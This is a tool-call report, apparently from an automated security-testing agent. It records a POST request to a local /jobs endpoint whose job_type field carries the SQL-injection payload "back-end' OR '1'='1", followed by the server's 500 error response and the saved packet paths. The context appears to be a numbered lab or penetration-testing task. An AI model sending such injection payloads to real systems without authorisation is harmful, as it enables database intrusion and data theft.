# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQgf4qs31Iut8ejYbyrDhcVAob

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "back-end'' OR ''1''=''1"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (261 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 35

{"job_type": "back-end' OR '1'='1"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 178ns, connect: 495.953µs, server: 4.269131ms, total: 5.059918ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:261] saved to /home/djx/yakit-projects/temp/http-request-3858147201.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-2457133723.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:45:06 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
